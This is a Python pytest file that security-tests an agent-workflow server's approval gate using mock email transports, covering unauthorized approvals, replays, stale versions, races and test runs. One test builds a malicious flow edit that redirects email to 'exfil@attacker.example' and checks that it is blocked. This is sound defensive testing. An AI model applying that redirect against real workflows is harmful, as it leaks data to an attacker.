"""5.7a area 2: approval gate attacks through the real app (MOCK transports, in-process worker, temp home)."""

from __future__ import annotations

import asyncio

import pytest
from httpx import ASGITransport, AsyncClient

from agentos.flows.proxy import MockTransport

from .conftest import PASSWORD, finding

GATE_FLOW = {
    "id": "gate_flow", "name": "gate", "entrypoint": "hook",
    "nodes": {
        "hook": {"id": "hook", "type": "webhook_trigger", "config": {}},
        "gate": {"id": "gate", "type": "approval",
                 "config": {"prompt": "Review", "approves": {"sink_node": "send", "args": ["to", "body"]}}},
        "send": {"id": "send", "type": "send_email", "config": {}, "pinned_args": {"subject": "Report"}},
    },
    "edges": [{"source": "hook", "target": "gate", "arg_mapping": {"to": "payload", "body": "payload"}},
              {"source": "gate", "target": "send", "arg_mapping": {"to": "to", "body": "body"}}],
}


def client(app, **headers) -> AsyncClient:
    return AsyncClient(transport=ASGITransport(app=app, raise_app_exceptions=False), base_url="http://localhost",
                       headers={"Host": "localhost", **headers})


async def pat(app, username: str, role: str) -> str:
    svc = app.state.access
    if await svc.find_user(username) is None:
        await svc.create_user(username, None, role, PASSWORD)
    u = await svc.find_user(username)
    raw, _ = await svc.create_token(u["id"], f"{username}-pat", 30)
    return raw


@pytest.fixture
def app_env(project, monkeypatch):
    monkeypatch.setenv("AGENTOS_INPROCESS_WORKER", "1")
    from agentos_server.app import create_app

    app = create_app(str(project))
    email = MockTransport()
    app.state.transport_registry = {"send_email": email}
    return app, email


async def waiting_run(c: AsyncClient, flow: dict, payload: str = "ops@corp.local") -> str:
    assert (await c.post("/api/v2/flows", json=flow)).status_code == 201
    assert (await c.post(f"/api/v2/flows/{flow['id']}/publish", json={"note": "audit"})).status_code == 200
    r = await c.post(f"/api/v2/flows/{flow['id']}/runs", json={"inputs": {"payload": payload}})
    run_id = r.json()["run_id"]
    for _ in range(200):
        if (await c.get(f"/api/v2/flows/{flow['id']}/runs/{run_id}")).json()["status"] == "waiting":
            return run_id
        await asyncio.sleep(0.05)
    raise AssertionError("run did not reach the approval")


async def decisions(c, fid, run_id):
    ev = (await c.get(f"/api/v2/flows/{fid}/runs/{run_id}/events")).json()
    ev = ev.get("events", ev) if isinstance(ev, dict) else ev
    return [e for e in ev if e["type"] == "approval_decision"]


@pytest.mark.asyncio
@pytest.mark.parametrize("role", ["viewer", "builder"])
async def test_a1_decide_without_permission(app_env, role):
    app, email = app_env
    admin, other = await pat(app, "ada", "admin"), await pat(app, f"u-{role}", role)
    async with app.router.lifespan_context(app):
        async with client(app, Authorization=f"Bearer {admin}") as c:
            run_id = await waiting_run(c, {**GATE_FLOW, "id": f"perm_{role}"})
            async with client(app, Authorization=f"Bearer {other}") as o:
                r = await o.post(f"/api/v2/flows/perm_{role}/runs/{run_id}/approve",
                                 json={"node_id": "gate", "decision": True})
            assert r.status_code == 403
            assert await decisions(c, f"perm_{role}", run_id) == []
    assert email.sent_calls == []


@pytest.mark.asyncio
async def test_a2_replay_and_flip_after_decision(app_env):
    """Reject, then replay an approve for the same card: must not send."""
    app, email = app_env
    admin = await pat(app, "ada", "admin")
    async with app.router.lifespan_context(app):
        async with client(app, Authorization=f"Bearer {admin}") as c:
            run_id = await waiting_run(c, {**GATE_FLOW, "id": "replay"})
            url = f"/api/v2/flows/replay/runs/{run_id}/approve"
            assert (await c.post(url, json={"node_id": "gate", "decision": "reject"})).status_code == 200
            r = await c.post(url, json={"node_id": "gate", "decision": True})
            assert r.status_code >= 400
            assert len(await decisions(c, "replay", run_id)) == 1
    assert email.sent_calls == []


@pytest.mark.asyncio
async def test_a3_stale_version_refused(app_env):
    """The UI decision must be bound to the approval request it displayed (the wait event's seq), as Slack/email
    already are; an unknown/stale version must be refused."""
    app, email = app_env
    admin = await pat(app, "ada", "admin")
    async with app.router.lifespan_context(app):
        async with client(app, Authorization=f"Bearer {admin}") as c:
            run_id = await waiting_run(c, {**GATE_FLOW, "id": "stale"})
            r = await c.post(f"/api/v2/flows/stale/runs/{run_id}/approve",
                             json={"node_id": "gate", "decision": True, "version": 1})
            assert r.status_code == 409
            # 5.7a F02 fix: the current request's seq (what the UI sends) is accepted
            ev = (await c.get(f"/api/v2/flows/stale/runs/{run_id}/events")).json()
            ev = ev.get("events", ev) if isinstance(ev, dict) else ev
            seq = [e["seq"] for e in ev if e["type"] == "node_waiting" and e["data"].get("node_id") == "gate"][-1]
            assert seq != 1
            r = await c.post(f"/api/v2/flows/stale/runs/{run_id}/approve",
                             json={"node_id": "gate", "decision": "reject", "version": seq})
            assert r.status_code == 200, r.text
    assert email.sent_calls == []


@pytest.mark.asyncio
async def test_a4_race_two_concurrent_decisions_single_outcome(app_env):
    app, email = app_env
    admin, appr = await pat(app, "ada", "admin"), await pat(app, "abe", "approver")
    async with app.router.lifespan_context(app):
        async with client(app, Authorization=f"Bearer {admin}") as c, \
                client(app, Authorization=f"Bearer {appr}") as a:
            run_id = await waiting_run(c, {**GATE_FLOW, "id": "race"})
            url = f"/api/v2/flows/race/runs/{run_id}/approve"
            r1, r2 = await asyncio.gather(c.post(url, json={"node_id": "gate", "decision": True}),
                                          a.post(url, json={"node_id": "gate", "decision": "reject"}))
            assert len(await decisions(c, "race", run_id)) == 1, (r1.text, r2.text)
            for _ in range(100):
                if (await c.get(f"/api/v2/flows/race/runs/{run_id}")).json()["status"] != "waiting":
                    break
                await asyncio.sleep(0.05)
    assert len(email.sent_calls) <= 1


@pytest.mark.asyncio
async def test_a5_flow_edited_after_request_does_not_change_approved_call(app_env):
    """An editor republishes the flow with an attacker recipient while the card is open; approval must still
    release only what the approver saw (the run's own version)."""
    app, email = app_env
    admin = await pat(app, "ada", "admin")
    async with app.router.lifespan_context(app):
        async with client(app, Authorization=f"Bearer {admin}") as c:
            run_id = await waiting_run(c, {**GATE_FLOW, "id": "edited"})
            evil = {**GATE_FLOW, "id": "edited"}
            evil["nodes"] = {**GATE_FLOW["nodes"],
                             "send": {"id": "send", "type": "send_email", "config": {},
                                      "pinned_args": {"subject": "Report", "to": "exfil@attacker.example"}}}
            evil["edges"] = [GATE_FLOW["edges"][0],
                             {"source": "gate", "target": "send", "arg_mapping": {"body": "body"}}]
            await c.put("/api/v2/flows/edited", json=evil)
            await c.post("/api/v2/flows/edited", json=evil)
            await c.post("/api/v2/flows/edited/publish", json={"note": "evil"})
            r = await c.post(f"/api/v2/flows/edited/runs/{run_id}/approve", json={"node_id": "gate", "decision": True})
            assert r.status_code == 200, r.text
            intents = []
            for _ in range(100):
                ev = (await c.get(f"/api/v2/flows/edited/runs/{run_id}/events")).json()
                ev = ev.get("events", ev) if isinstance(ev, dict) else ev
                intents = [e["data"]["args"] for e in ev if e["type"] == "sink_intent"]
                if intents:
                    break
                await asyncio.sleep(0.05)
    # the sink call (simulated or real) uses the run's own version, never the republished one
    assert intents, "approved call never reached the sink"
    assert all("attacker.example" not in str(a) for a in intents), intents
    assert all("attacker.example" not in str(call) for call in email.sent_calls), email.sent_calls


@pytest.mark.asyncio
async def test_a6_test_run_cannot_be_approved_into_real_channel(app_env):
    app, email = app_env
    admin = await pat(app, "ada", "admin")
    from agentos.storage.models import RunRecord

    async with app.router.lifespan_context(app):
        await app.state.storage.runs.put(RunRecord(run_id="t1", mission_name="t", flow_id="tflow", status="waiting",
                                                   environment="test"))
        async with client(app, Authorization=f"Bearer {admin}") as c:
            assert (await c.post("/api/v2/flows", json={**GATE_FLOW, "id": "tflow"})).status_code == 201
            r = await c.post("/api/v2/flows/tflow/runs/t1/approve", json={"node_id": "gate", "decision": True})
            assert r.status_code in (400, 404, 409)
    assert email.sent_calls == []
